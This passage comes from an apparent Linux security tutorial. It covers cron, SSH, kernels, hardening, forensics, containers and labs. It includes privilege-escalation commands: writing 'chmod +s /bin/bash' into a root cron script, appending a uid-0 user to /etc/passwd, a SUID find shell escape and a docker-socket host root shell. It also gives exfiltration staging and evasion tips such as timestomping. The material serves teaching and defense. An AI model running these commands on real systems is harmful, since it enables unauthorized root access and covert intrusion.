0 9 * * 1-5            # weekdays (Monday-Friday) at 09:00
```

### Crontab Management Commands

```bash
crontab -l              # show the current user's cron jobs
crontab -e                # edit cron jobs
crontab -r                  # delete all cron jobs
sudo crontab -u username -l   # show another user's crontab
```

### System-Level Cron

| Location | Function |
|---|---|
| `/etc/crontab` | System-level cron schedule |
| `/etc/cron.d/` | Cron jobs installed by additional packages |
| `/etc/cron.daily/`, `/etc/cron.weekly/`, `/etc/cron.monthly/` | Time-based script directories |

```bash
cat /etc/crontab
ls /etc/cron.d/
```

### at — One-Time Scheduling

```bash
echo "command" | at 14:30       # execute once at 14:30
at now + 5 minutes                 # execute in 5 minutes
atq                                  # show scheduled at jobs
atrm 1                                # delete a job (by ID)
```

### 🎯 Red Team Perspective — Cron-based Privilege Escalation

```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
find / -writable -type f 2>/dev/null | grep -i cron
```

**Classic scenario:** If a cron job executed by root references a script writable by a regular user (e.g., in the `/tmp` directory), modifying that script makes it possible to obtain a root shell.

**Example attack:**
```bash
# If the root cron executes /opt/backup.sh and the file is writable:
echo '#!/bin/bash' > /opt/backup.sh
echo 'chmod +s /bin/bash' >> /opt/backup.sh
# When the cron runs, /bin/bash becomes SUID → root shell
```

### ✅ Key takeaways

1. Cron syntax: minute, hour, day of month, month, day of week
2. `crontab -e` — user-level; `/etc/crontab`, `/etc/cron.d/` — system-level
3. Writable cron scripts are one of the most classic Linux privilege escalation vectors
4. Tools like `pspy` help monitor cron/process activity in real time without root permission

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 14. SSH (Secure Shell)

### What Is SSH

A protocol providing encrypted, secure remote access over a network — the encrypted replacement for Telnet.

```bash
ssh username@remote_host              # standard connection
ssh -p 2222 username@remote_host        # with a custom port
ssh -i private_key username@remote_host   # with a custom key
```

### SSH Key-Based Authentication

**How it works:** A public/private key pair is generated — the public key is placed on the server, the private key is kept locally. The server sends a challenge encrypted with the public key; only the client holding the matching private key can solve it.

```bash
ssh-keygen -t ed25519 -C "email@example.com"     # generate a new key pair (ed25519 recommended)
ssh-keygen -t rsa -b 4096                            # RSA alternative

ssh-copy-id username@remote_host        # copy the public key to the remote server
cat ~/.ssh/id_ed25519.pub >> ~/.ssh/authorized_keys   # manual addition method
```

### Important SSH Files

| File | Function |
|---|---|
| `~/.ssh/id_rsa` / `id_ed25519` | Private key (should never be shared with anyone) |
| `~/.ssh/id_rsa.pub` / `id_ed25519.pub` | Public key |
| `~/.ssh/authorized_keys` | Public keys that can log in to this account |
| `~/.ssh/known_hosts` | Fingerprints of previously connected servers |
| `/etc/ssh/sshd_config` | SSH server configuration |
| `/etc/ssh/ssh_config` | SSH client configuration |

### sshd_config — Important Parameters

```
PermitRootLogin no           # disallow direct root login via SSH
PasswordAuthentication no      # allow only key-based auth
Port 2222                        # change the default port 22
AllowUsers alice bob                # allow only specific users
MaxAuthTries 3                        # attempt limit against brute-force
```

```bash
sudo systemctl restart sshd    # restart after configuration changes
sshd -T                           # check the active configuration (test mode)
```

### SSH Tunneling / Port Forwarding

```bash
# Local Port Forwarding — reach a service on a remote network via a local port
ssh -L 8080:internal-server:80 user@jump-host

# Remote Port Forwarding — expose your own local service to a remote network
ssh -R 8080:localhost:80 user@remote-host

# Dynamic Port Forwarding (SOCKS proxy)
ssh -D 1080 user@remote-host
```

**Importance for red teams:** SSH tunneling is a core technique for bypassing firewalls during pivoting/lateral movement and reaching internal networks (e.g., servers behind a DMZ).

### SCP & SFTP

```bash
scp file.txt user@remote:/path/          # transfer a file
scp -r directory/ user@remote:/path/        # transfer a directory (recursive)
scp user@remote:/path/file.txt .              # transfer from remote to local

sftp user@remote_host        # interactive SFTP session
```

### 🎯 Red Team Perspective

```bash
cat ~/.ssh/authorized_keys       # which keys are authorized on a compromised account
cat ~/.ssh/known_hosts             # which servers have been connected to previously
find / -name "id_rsa*" 2>/dev/null   # find forgotten private keys
```

**Why it matters:** Forgotten SSH private keys on the file system are one of the most valuable finds for lateral movement, since they can grant direct access to other servers.

### ✅ Key takeaways

1. SSH key-based auth is more secure than password-based — not open to brute-force
2. `PermitRootLogin no` + `PasswordAuthentication no` — the basics of SSH hardening
3. SSH tunneling (`-L`, `-R`, `-D`) — an invaluable technique for pivoting
4. Finding forgotten private keys (`find / -name "id_rsa*"`) — an important part of lateral movement recon

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 15. File Compression & Archiving

### tar — Archiving

```bash
tar -cvf archive.tar file1 file2         # create an archive (c=create, v=verbose, f=file)
tar -xvf archive.tar                        # extract an archive (x=extract)
tar -tvf archive.tar                          # show archive contents (without extracting)
tar -czvf archive.tar.gz directory/               # create a gzip-compressed archive
tar -xzvf archive.tar.gz                            # extract a gzip archive
tar -cjvf archive.tar.bz2 directory/                  # bzip2-compressed archive
tar -xjvf archive.tar.bz2                               # extract a bzip2 archive
```

### gzip / gunzip

```bash
gzip file.txt              # compresses file.txt, creates file.txt.gz (deletes the original)
gunzip file.txt.gz            # extracts the archive
gzip -k file.txt                # compress while keeping the original file
```

### zip / unzip

```bash
zip archive.zip file1 file2       # create a zip archive
zip -r archive.zip directory/        # compress a directory recursively
unzip archive.zip                       # extract the archive
unzip -l archive.zip                       # show contents (without extracting)
unzip -P password archive.zip                # extract a password-protected archive
```

### Comparison of Compression Formats

| Format | Speed | Compression Ratio | Use |
|---|---|---|---|
| gzip (.gz) | Fast | Medium | Most widespread, compressing log files |
| bzip2 (.bz2) | Slow | Good | For large files |
| xz (.xz) | Slowest | Best | When maximum compression is needed |
| zip | Medium | Medium | Cross-platform (compatibility with Windows) |

### 🎯 Red Team Perspective

**Data Exfiltration Scenario:**
```bash
tar -czvf /tmp/data.tar.gz /var/www/html/uploads/     # bring data into a compact format
# Then transfer it via netcat, scp, or another channel
```

**Security note:** Large-volume, unusual archiving commands (especially in `/tmp` or hidden directories) may be flagged by SIEM/EDR systems as a data exfiltration attempt.

### ✅ Key takeaways

1. `tar` — archiving, `gzip`/`bzip2`/`xz` — compression (usually used together with tar)
2. `tar -czvf` = the most commonly used combination (create + gzip + verbose)
3. `unzip -P` — for extracting password-protected zip archives
4. Large archiving activity can be the first step in data exfiltration scenarios

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 16. Disk & Storage Management

### Disk Overview

```bash
lsblk               # show all block devices (disk, partition) as a tree
df -h                  # show mounted file systems' usage (human-readable)
du -sh /path/            # show the space a directory occupies (summary, human-readable)
du -sh /path/* | sort -rh   # sort the largest files/directories in a directory
fdisk -l                     # show all disks, partition tables
```

### Partitioning

```bash
sudo fdisk /dev/sdb        # MBR-based partitioning tool (interactive)
sudo parted /dev/sdb          # alternative tool supporting GPT
```

### Creating a File System (Formatting)

```bash
sudo mkfs.ext4 /dev/sdb1      # create an ext4 file system
sudo mkfs.xfs /dev/sdb1          # create an XFS file system
sudo mkfs.vfat /dev/sdb1           # FAT32 (for USB drives)
```

### Mount & Unmount

```bash
sudo mount /dev/sdb1 /mnt/data       # mount a partition
sudo umount /mnt/data                  # unmount
cat /etc/fstab                            # file systems mounted automatically at boot
```

**`/etc/fstab` Example:**
```
/dev/sdb1   /mnt/data   ext4   defaults   0   2
```

### LVM (Logical Volume Manager)

**What it is:** An abstraction layer that converts physical disks into "logical volumes," allowing sizes to be dynamically resized.

```bash
pvcreate /dev/sdb          # create a physical volume
vgcreate myvg /dev/sdb        # create a volume group
lvcreate -L 10G -n mylv myvg     # create a logical volume (10GB)
lvextend -L +5G /dev/myvg/mylv     # extend a logical volume
```

### Swap

```bash
free -h                     # show memory and swap usage
sudo swapon /swapfile           # activate a swap file
sudo swapoff /swapfile             # deactivate swap
cat /proc/swaps                       # show active swap devices
```

### 🎯 Red Team & Forensics Perspective

```bash
df -h                                    # check disk space (e.g., is it full due to malicious activity?)
lsblk                                       # check for unknown, hidden partitions
du -sh /* 2>/dev/null | sort -rh              # find abnormally large directories (a sign of data staging)
```

**Forensics note:** Deleted files that still have an open file handle can be recovered via `/proc/[PID]/fd/` — logs deleted by attackers can sometimes be found this way.

### ✅ Key takeaways

1. `lsblk`/`df -h` — the first commands to see disks and partitions
2. `/etc/fstab` — the list of file systems mounted automatically at boot
3. LVM — provides the ability to dynamically manage disk sizes
4. Abnormal disk usage can be a sign of data staging/exfiltration

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 17. Kernel & Modules

### Kernel Version

```bash
uname -a               # show all system/kernel information
uname -r                  # show only the kernel version
cat /proc/version           # kernel version + compiler information
```

**Security perspective:** The kernel version is the first thing checked to determine whether known "kernel exploits" (for privilege escalation) can be applied (e.g., Dirty COW, Dirty Pipe).

### Kernel Modules

**What they are:** Pieces of code that can be added to/removed from the kernel at runtime (without requiring a restart) — drivers, file system support, etc.

```bash
lsmod                        # show all loaded modules
modinfo module_name             # detailed information about a module
sudo modprobe module_name          # load a module
sudo modprobe -r module_name         # remove a module
sudo insmod /path/module.ko            # load a module directly from a file path
sudo rmmod module_name                    # remove a module (without checking dependencies)
```

**Security note:** A user with kernel module loading (`insmod`) permission can load a kernel-level backdoor (rootkit). This requires the highest level of authority and must be handled carefully.

### sysctl — Managing Kernel Parameters

```bash
sysctl -a                     # show all kernel parameters
sysctl net.ipv4.ip_forward       # show a specific parameter
sudo sysctl -w net.ipv4.ip_forward=1     # change a value temporarily
cat /etc/sysctl.conf                       # the permanent configuration file
```

### Important Security-related sysctl Parameters

| Parameter | Function |
|---|---|
| `net.ipv4.ip_forward` | Enable/disable IP forwarding (router mode) |
| `net.ipv4.conf.all.rp_filter` | Reverse path filtering — against IP spoofing |
| `net.ipv4.tcp_syncookies` | SYN cookie defense against SYN flood |
| `kernel.randomize_va_space` | ASLR (Address Space Layout Randomization) level |
| `net.ipv4.icmp_echo_ignore_all` | Completely disable ICMP ping responses |

```bash
sudo sysctl -w net.ipv4.tcp_syncookies=1
```

### Kernel Exploits (Privilege Escalation)

**Dirty COW (CVE-2016-5195):** Exploits a race condition in the copy-on-write mechanism to obtain write access to read-only files.

**Dirty Pipe (CVE-2022-0847):** A vulnerability in the Linux pipe buffer, allowing unauthorized writes to read-only files.

```bash
uname -r                          # check the kernel version
searchsploit linux kernel 5.4        # search for known kernel exploits
```

**Important note:** Kernel exploits can crash the system — should not be tested anywhere other than a real pentest environment.

### 🎯 Red Team Perspective

```bash
uname -a                                       # get the kernel version
searchsploit $(uname -r)                          # search for matching exploits
cat /proc/sys/kernel/randomize_va_space              # check ASLR status
```

### ✅ Key takeaways

1. `uname -a` — the first command for checking the kernel version, the start of kernel exploit searching
2. Kernel modules (`insmod`/`modprobe`) — root-level power, must be handled carefully
3. `sysctl` — for managing kernel parameters at runtime
4. Dirty COW/Dirty Pipe — classic privilege escalation vulnerabilities of outdated kernels

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 18. Linux Security Modules

### SELinux (Security-Enhanced Linux)

**What it is:** A security module developed by the NSA providing Mandatory Access Control (MAC) — active by default on RHEL/CentOS/Fedora.

**Principle:** In addition to traditional Linux permissions (DAC — Discretionary Access Control), a "label" (context) is assigned to every process and file, and additional rules are enforced based on these labels.

```bash
getenforce                   # show SELinux status (Enforcing/Permissive/Disabled)
sestatus                       # detailed status
sudo setenforce 0                 # temporarily switch to Permissive mode (for testing)
sudo setenforce 1                    # return to Enforcing mode

ls -Z file.txt                        # show a file's SELinux context
ps -Z                                    # show processes' SELinux context
```

**SELinux Modes:**

| Mode | Behavior |
|---|---|
| **Enforcing** | Enforces rules, blocks violations |
| **Permissive** | Checks rules, but doesn't block (only logs) — for testing |
| **Disabled** | SELinux completely off |

### AppArmor

**What it is:** A MAC system used on Ubuntu/Debian, alternative to SELinux — based on file paths, simpler than SELinux.

```bash
sudo aa-status                   # show AppArmor status
sudo aa-enforce /etc/apparmor.d/profile_name    # switch a profile to enforce mode
sudo aa-complain /etc/apparmor.d/profile_name      # switch a profile to complain (log-only) mode
```

### SELinux vs AppArmor

| | SELinux | AppArmor |
|---|---|---|
| **Approach** | Label-based (a tag on every object) | Path-based (based on the file path) |
| **Complexity** | High, powerful | Simpler, easier to learn |
| **Default Distro** | RHEL, CentOS, Fedora | Ubuntu, Debian, SUSE |

### 🎯 Red Team Perspective

```bash
getenforce                          # check if SELinux is active
sudo aa-status                        # check if AppArmor is active
```

**Why it matters:** On systems with SELinux/AppArmor active, ordinary Linux privilege escalation techniques (e.g., SUID binary exploitation) can be blocked — this creates additional difficulty during a pentest and may require MAC bypass techniques.

### ✅ Key takeaways

1. SELinux/AppArmor — Mandatory Access Control systems that work in addition to traditional DAC
2. `getenforce`/`sestatus` — for SELinux, `aa-status` — for AppArmor status
3. SELinux is label-based (RHEL family), AppArmor is path-based (Debian family)
4. When these systems are active, ordinary privesc techniques face an additional obstacle

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 19. Privilege Escalation Vectors

### SUID/SGID Binary Exploitation

```bash
find / -perm -4000 -type f 2>/dev/null    # find SUID binaries
```

**GTFOBins:** The name of every found SUID binary is checked against `gtfobins.github.io` — this site documents which standard Linux binaries (find, vim, nmap, etc.) can be used for shell escape when in a SUID state.

**Example (when find is SUID):**
```bash
find . -exec /bin/sh -p \; -quit
```

### Sudo Misconfiguration

```bash
sudo -l    # show commands allowed with NOPASSWD
```

If a certain binary (e.g., `vim`, `less`, `python`) is allowed with NOPASSWD in the `sudo -l` output, it may be possible to obtain a root shell by checking that binary's sudo section on GTFOBins.

### Cron Job Misconfiguration

As explained in the previous section — scripts executed by root but writable by a regular user.

```bash
cat /etc/crontab
find / -writable -type f 2>/dev/null | xargs ls -la 2>/dev/null | grep root
```

### Writable `/etc/passwd`

If the `/etc/passwd` file is writable (rare, but a possible misconfiguration), it's possible to add a new root user:

```bash
openssl passwd -1 -salt xyz password123    # generate a hash
echo 'newroot:HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
```

### Kernel Exploits

As explained in the previous section (Dirty COW, Dirty Pipe) — outdated kernel versions.

### Capabilities

**What they are:** A mechanism for granting root's full authority to binaries in "divided" pieces — provides more precise control than SUID.

```bash
getcap -r / 2>/dev/null      # find all files/binaries with capabilities
```

**Example:** A Python binary with the `cap_setuid` capability can be exploited to escalate to root (documented in GTFOBins).

### PATH Hijacking

As explained in the previous section — a writable directory in `$PATH`, or a root script using a relative path.

### NFS `no_root_squash`

**What it is:** If `no_root_squash` is active in an NFS export configuration, files created as root by the client remain root-owned on the server too — this can be exploited for privesc by uploading a SUID root binary.

```bash
cat /etc/exports          # check NFS export configuration (server side)
showmount -e target_ip       # show available NFS exports remotely
```

### Automated Enumeration Tools

| Tool | Function |
|---|---|
| **LinPEAS** | The most widely used, colored, comprehensive privesc enumeration script |
| **linux-smart-enumeration (LSE)** | Level-based (0,1,2) enumeration, less "noisy" |
| **pspy** | Real-time process/cron activity monitoring without root permission |
| **LinEnum** | Older, but still-used alternative |

```bash
./linpeas.sh                    # full automatic enumeration
./lse.sh -l 1                     # scan at level 1 detail
./pspy64                             # real-time process monitoring
```

### 🎯 Systematic Privesc Methodology

```
1. System information: uname -a, cat /etc/os-release
2. User/group information: id, sudo -l, cat /etc/passwd
3. SUID/SGID/Capability: find / -perm -4000, getcap -r /
4. Cron/service: cat /etc/crontab, systemctl list-units
5. Network: ss -tulnp, cat /etc/hosts
6. Automated tool: confirm with LinPEAS/LSE
```

### ✅ Key takeaways

1. SUID binary + GTFOBins = the fastest manual privesc check method
2. `sudo -l` — the first step in checking NOPASSWD permissions
3. LinPEAS/pspy — standard tools that save time in real pentests
4. Privesc always requires a systematic approach — if one vector doesn't work, move to the next

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 20. Linux Hardening

### User & Authentication Hardening

```bash
passwd -l username              # lock the account (disable login)
chage -M 90 username                # set the password's maximum age to 90 days
chage -l username                     # show the user's password policy
```

**Recommendations:**
- `PermitRootLogin no` — disallow direct root login via SSH
- Strong password policy (`pam_pwquality`)
- Brute-force protection with Fail2ban

### Fail2ban

**What it is:** A tool that monitors log files, detects repeated failed login attempts, and temporarily blocks the relevant IP.

```bash
sudo apt install fail2ban
sudo systemctl enable fail2ban
fail2ban-client status                     # show active jails
fail2ban-client status sshd                   # show the sshd jail's status
fail2ban-client set sshd unbanip 1.2.3.4         # manually unban an IP
```

### Firewall — UFW & iptables

```bash
sudo ufw enable                    # activate UFW
sudo ufw allow 22/tcp                 # allow SSH
sudo ufw allow from 192.168.1.0/24        # allow a specific subnet
sudo ufw deny 23                             # disallow Telnet
sudo ufw status verbose                         # show active rules
```

```bash
sudo iptables -L -v -n            # show active rules
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -j DROP        # block by default
```

### File System Hardening

```bash
chmod 700 /root                     # only root access to the root home directory
chmod 600 /etc/shadow                  # only root read/write on the shadow file
mount -o noexec,nosuid /tmp               # disallow execute/SUID in /tmp (set in fstab)
```

### Service Minimization

```bash
systemctl list-units --type=service --state=running   # show running services
systemctl disable telnet                                  # disable unnecessary/insecure services
```

**Principle (Attack Surface Reduction):** Every unused service is a potential entry point. Only necessary services should remain active.

### Automatic Updates

```bash
sudo apt install unattended-upgrades    # automate security updates
sudo dpkg-reconfigure unattended-upgrades
```

### AIDE (Advanced Intrusion Detection Environment)

**What it is:** A file integrity monitoring tool that detects changes in critical files.

```bash
sudo apt install aide
sudo aideinit                    # create an initial baseline
sudo aide --check                   # compare changes against the baseline
```

### 🎯 Hardening Checklist

```
✅ SSH: PermitRootLogin no, PasswordAuthentication no, key-based auth
✅ Firewall: only necessary ports open (UFW/iptables)
✅ Fail2ban: brute-force protection active
✅ Services: unused ones disabled
✅ Password policy: minimum length, complexity, expiry
✅ System updates: automated
✅ File integrity monitoring: baseline set up with AIDE
✅ SELinux/AppArmor: in enforcing mode
```

### ✅ Key takeaways

1. Fail2ban + firewall + SSH key-auth = the core trio
2. Attack surface reduction — every unused service is a risk
3. AIDE — for detecting unauthorized changes in the file system
4. Hardening is not a one-time task — it's a continuous process (updates, monitoring)

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 21. Log Analysis & Forensics

### Live Response — Initial Data Collection

```bash
date                                  # current date/time
uptime                                  # how long the system has been up
w                                          # who, from where, since when logged in
who -a                                       # detailed login sessions
last -20                                       # last 20 logins
uname -a                                          # system/kernel information
```

### Suspicious Process Analysis

```bash
ps auxf                          # show the process tree (parent-child relationships)
lsof -p PID                         # all files/sockets a process has open
ls -la /proc/PID/exe                   # the real path of the process's executable
cat /proc/PID/cmdline                     # the process's full execution command
netstat -tulnp | grep PID                    # network connections a process has opened
```

### Suspicious Network Activity

```bash
ss -tulnp                              # all open ports and listening processes
netstat -antp | grep ESTABLISHED          # active connections
lsof -i                                      # all network-related open files
```

### File System Analysis

```bash
find / -mtime -1 -type f 2>/dev/null              # files modified in the last 24 hours
find / -newer /etc/passwd -type f 2>/dev/null        # files modified after a certain file
find / -perm -4000 -newer /etc/hostname 2>/dev/null     # recently added SUID files
```

### `stat` — File Metadata

```bash
stat file.txt
```

```
Access: 2026-01-01 10:00:00      # last read time (atime)
Modify: 2026-01-01 09:00:00      # last content change (mtime)
Change: 2026-01-01 09:30:00      # last metadata change (ctime) — permission, ownership
```

**Forensics significance:** MACtime (mtime, atime, ctime) analysis is used to determine when an attacker touched the system, which files they modified. But note: these timestamps can be manipulated with the `touch` command (antiforensics).

### Attack Indicators in Log Files

```bash
grep "Failed password" /var/log/auth.log | wc -l         # brute-force attempts
grep "Accepted password" /var/log/auth.log                  # successful logins
grep -i "sudo" /var/log/auth.log                               # sudo usage
awk '{print $1, $2, $3}' /var/log/auth.log | uniq -c | sort -rn   # time-based anomaly
```

### Bash History Analysis

```bash
cat ~/.bash_history
find / -name ".bash_history" 2>/dev/null    # find all users' histories
```

**Antiforensics information (for detection purposes only):** Attackers can hide their history with `unset HISTFILE`, `export HISTSIZE=0`, or `history -c` commands — this is a suspicious sign in itself, as it leaves `.bash_history` empty.

### 🎯 Systematic Forensics Approach

```
1. Volatile data (RAM, active processes, network connections) — must be collected first
2. Log files (auth.log, syslog) are analyzed
3. File system changes (mtime/ctime) are checked
4. User history (bash_history) is investigated
5. Persistence mechanisms (cron, systemd, SSH keys) are checked
```

### ✅ Key takeaways

1. `lsof`, `ps auxf`, `netstat` — the foundation of live system investigation
2. MACtime analysis (`stat`) — for determining when file changes occurred, but open to manipulation
3. `/var/log/auth.log` — the main source for brute-force and sudo activity
4. Volatile data (RAM, active processes) must always be collected first — it's lost when the system shuts down

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 22. Linux Malware Basics

### Persistence Mechanisms

**What they are:** Methods an attacker uses to ensure repeated access to a system.

| Method | How it works |
|---|---|
| **Cron job** | Scheduled, hidden command execution |
| **SSH authorized_keys** | Passwordless access by adding your own public key |
| **Systemd service** | Registering a malicious script as a legitimate service |
| **`.bashrc`/`.profile`** | Automatically executes every time the user opens a terminal |
| **SUID backdoor** | Adding SUID to `/bin/bash` for a root shell at any time |
| **rc.local** | Automatic execution at boot (on older systems) |

```bash
# Persistence check examples
crontab -l
cat ~/.ssh/authorized_keys
systemctl list-units --type=service --state=running
cat ~/.bashrc | tail -20
find / -perm -4000 -user root 2>/dev/null | grep -v -E "^/usr/bin|^/usr/sbin|^/bin|^/sbin"
```

### Rootkit Types

| Type | Explanation |
|---|---|
| **User-mode rootkit** | Hides its traces by modifying ordinary binaries (ls, ps, netstat) |
| **Kernel-mode rootkit** | Loaded as a kernel module, manipulates system calls (syscalls) |
| **LD_PRELOAD rootkit** | Changes function behaviors via shared library injection |

```bash
# Checking for a hidden process based on LD_PRELOAD
cat /etc/ld.so.preload    # should usually be empty on legit systems
```

### Rootkit Detection Tools

```bash
sudo rkhunter --check         # Rootkit Hunter — checks known rootkit signatures
sudo chkrootkit                  # alternative rootkit scanner
sudo debsums -c                     # compare package files' checksums with the original (change detection)
```

### Suspicious Binary Indicators

```bash
file /usr/bin/ls                     # check the file's true type (does it match its name?)
md5sum /bin/ls                          # compare the checksum with a known "clean" version
strings /path/to/suspicious_binary          # show readable text inside the binary (search for IP, domain)
ltrace ./binary                                # trace library calls
strace ./binary                                   # trace system calls (syscalls)
```

### Network-based Detection

```bash
ss -tulnp                       # find processes listening on unknown ports
lsof -i -P -n | grep LISTEN        # the same information, alternative format
```

**Suspicious signs:** Processes listening on unknown high ports, binaries executed from directories like `/tmp`, `/dev/shm`, malicious processes disguised with ordinary binary names (e.g., `[kworker]`).

### 🎯 Red Team Perspective — Hiding Your Own Activity (For Defense Testing)

This knowledge is only for **authorized pentesting**, for testing defense mechanisms:

- Disguising file names as a legitimate system process (`[kworker/0:1]`)
- Executing from memory-based file systems like `/dev/shm` (leaves no disk trace)
- Timestomping (aligning file timestamps with legitimate files using `touch -r`)

**Important note:** These techniques should only be used in pentests conducted with written permission, for the purpose of testing the defense team's (blue team) detection capability.

### ✅ Key takeaways

1. Checking persistence mechanisms (cron, SSH keys, systemd, bashrc) is the first detection step
2. `rkhunter`/`chkrootkit` — automated rootkit scanners
3. `strings`, `strace`, `ltrace` — essential tools for analyzing suspicious binaries
4. Processes listening on unknown ports are the simplest indicator of compromise

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 23. Linux Enumeration Tools

### Manual Enumeration Methodology

```bash
# System information
uname -a; cat /etc/os-release; hostname

# User/group
id; whoami; sudo -l; cat /etc/passwd

# File system
find / -perm -4000 2>/dev/null
find / -writable -type d 2>/dev/null

# Network
ip addr; ss -tulnp; cat /etc/hosts

# Processes
ps aux; ps -ef

# Cron
cat /etc/crontab; ls -la /etc/cron.d/
```

### LinPEAS

**What it is:** "Linux Privilege Escalation Awesome Script" — the most widely used automated enumeration script, prioritizes results with colored output (red = high-likelihood vulnerability).

```bash
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_output.txt
```

### linux-smart-enumeration (LSE)

```bash
./lse.sh -l 0    # level 0 — basic information only
./lse.sh -l 1      # level 1 — more detailed
./lse.sh -l 2        # level 2 — fully detailed (slower)
```

**LinPEAS vs LSE:** LinPEAS is more comprehensive but "noisier" (gives more information), LSE gives a more focused result with a level-based approach.

### pspy

**What it is:** A tool that monitors running processes and cron activity on a system in real time without root permission — works by reading the `/proc` file system, doesn't require special permission.

```bash
chmod +x pspy64
./pspy64        # start real-time process/cron monitoring
```

**Why it matters:** Seeing exactly when and with what command cron jobs execute is invaluable — especially for detecting short-lived, quickly-finishing processes (ordinary `ps` can miss these).

### linux-exploit-suggester

```bash
./linux-exploit-suggester.sh    # suggests known exploits matching the kernel version
```

### Tool Selection Summary

| Scenario | Tool |
|---|---|
| Quick, initial look | Manual commands (`id`, `sudo -l`, `find`) |
| Comprehensive, automated scan | LinPEAS |
| Less "noise," level-based approach | LSE |
| Real-time cron/process activity monitoring | pspy |
| Kernel exploit matching | linux-exploit-suggester |

### 🎯 Practical Pentest Flow

```bash
# 1. Manual initial look
id && sudo -l

# 2. Automated comprehensive scan
./linpeas.sh | tee linpeas_out.txt

# 3. Real-time monitoring (while waiting for root cron jobs)
./pspy64

# 4. Kernel exploit matching
./linux-exploit-suggester.sh
```

### ✅ Key takeaways

1. Manual enumeration skill should be learned before automated tools (for fundamental understanding)
2. LinPEAS — the most widely used, "checks everything" tool
3. pspy — an invaluable way to monitor cron/process activity without root
4. Tools aren't a substitute for manual knowledge, they're an accelerator — fundamental knowledge is needed to understand the results

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 24. Containers & Namespaces

### Linux Namespaces

**What they are:** A kernel feature that isolates processes from each other — forms the foundation of container technology (Docker).

| Namespace | What It Isolates |
|---|---|
| **PID** | Process IDs — every namespace has its own PID 1 |
| **Network** | Network interfaces, IP addresses, routing table |
| **Mount** | File system mount points |
| **UTS** | Hostname and domain name |
| **IPC** | Inter-process communication (shared memory, semaphores) |
| **User** | UID/GID mapping — "root" within the namespace can be a regular user on the host |

```bash
lsns                        # show all namespaces on the system
ls -la /proc/PID/ns/            # show a specific process's namespaces
unshare --pid --fork bash          # open bash in a new PID namespace
```

### Cgroups (Control Groups)

**What it is:** A kernel feature that limits/measures processes' resource usage (CPU, memory, disk I/O).

```bash
cat /sys/fs/cgroup/memory/memory.limit_in_bytes    # show the memory limit (cgroup v1)
systemd-cgtop                                          # real-time resource usage
```

### Docker Basics

```bash
docker ps                     # show running containers
docker images                    # show local images
docker run -it ubuntu bash          # start an interactive container
docker exec -it container_id bash      # access a running container
docker inspect container_id               # detailed configuration information
```

### Docker Security Risks

**Docker Socket Risk:** A user with access to `/var/run/docker.sock` is effectively equal to root on the host, because they can create a new privileged container that mounts the host file system.

```bash
# Obtaining a root shell on the host when there's access to the docker socket (for authorized testing only)
docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash
```

**Privileged Container Risk:** A container started with the `--privileged` flag gains access to almost all of the host's kernel features, creating a major vector for container escape.

```bash
docker run --privileged -it ubuntu bash    # example of a dangerous configuration
```

### Container Escape Vectors

| Vector | Explanation |
|---|---|
| **Docker socket mount** | Access to the Docker daemon from within a container — creating a new container on the host |
| **Privileged mode** | Kernel capabilities not being restricted |
| **Host PID/Network namespace** | Sharing the host's process/network view via `--pid=host` or `--network=host` |
| **Kernel exploit** | Since the host kernel is shared, a kernel-level vulnerability can allow escaping from a container to the host |

### A Brief Look at Kubernetes

**What it is:** A platform that orchestrates (manages, scales) containers — manages multiple Docker hosts as a unified cluster.

```bash
kubectl get pods                # show running pods
kubectl get nodes                  # show nodes in the cluster
kubectl describe pod pod_name         # detailed information about a pod
```

**Security note:** Kubernetes itself has an additional attack surface — topics like RBAC misconfiguration, an exposed API server, weak Secret management require separate in-depth study.

### 🎯 Red Team Perspective

```bash
ls -la /var/run/docker.sock        # check the docker socket's existence and permissions
cat /proc/1/cgroup                    # check whether you're inside a container
groups                                  # check whether you're in the docker group
```

**How to know if you're inside a container:**
```bash
cat /proc/1/cgroup | grep docker    # if there's a result, you're most likely inside a container
ls -la / | grep .dockerenv             # the existence of the .dockerenv file can be an indicator
```

### ✅ Key takeaways

1. Namespaces = isolation, Cgroups = resource limits — the two main components of containers
2. Access to the docker socket = effective host root, must be managed very carefully
3. `--privileged` containers — the most commonly exploited configuration for container escape
4. Kubernetes creates an additional, separate attack surface

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 25. Linux Labs

### Local Lab with VirtualBox / VMware

**Networking modes (recalled from the Networking Roadmap):**

| Mode | Behavior |
|---|---|
| **NAT** | The VM goes out to the internet, isn't visible from outside (default) |
| **Bridged** | The VM appears as a real device |
| **Host-Only** | Connection only with the host, no internet |
| **Internal Network** | Only between VMs on the same internal network (the safest choice) |

**Practical rule:** Use **Internal Network** or **Host-Only** in labs set up for vulnerability testing — this prevents accidental impact on the real network.

### Kali Linux — The Attacker Machine

```bash
sudo apt update && sudo apt full-upgrade -y    # update the system
```

Kali ships with Nmap, Metasploit, Wireshark, Burp Suite, LinPEAS, and 600+ other tools. Added to the lab as the machine playing the attacker role.

### Vulnerable Target Machines (Vulnerable VMs)

| Platform | Feature |
|---|---|
| **VulnHub** | Free, downloadable, pre-made vulnerable VM images |
| **HackTheBox (HTB)** | Online, live machines, various difficulty levels |
| **TryHackMe (THM)** | Beginner-friendly, step-by-step explained rooms |
| **OverTheWire (Bandit)** | SSH-based, a teaching platform for developing command-line skills |

```bash
ssh bandit0@bandit.labs.overthewire.org -p 2220    # example of connecting to the Bandit lab
```

### Docker-based Mini Labs

```bash
docker run -d -p 2222:22 vulnerables/web-dnd     # example of a vulnerable container
docker pull vulhub/struts2    # Vulhub — a collection of Docker-based vulnerable labs
```

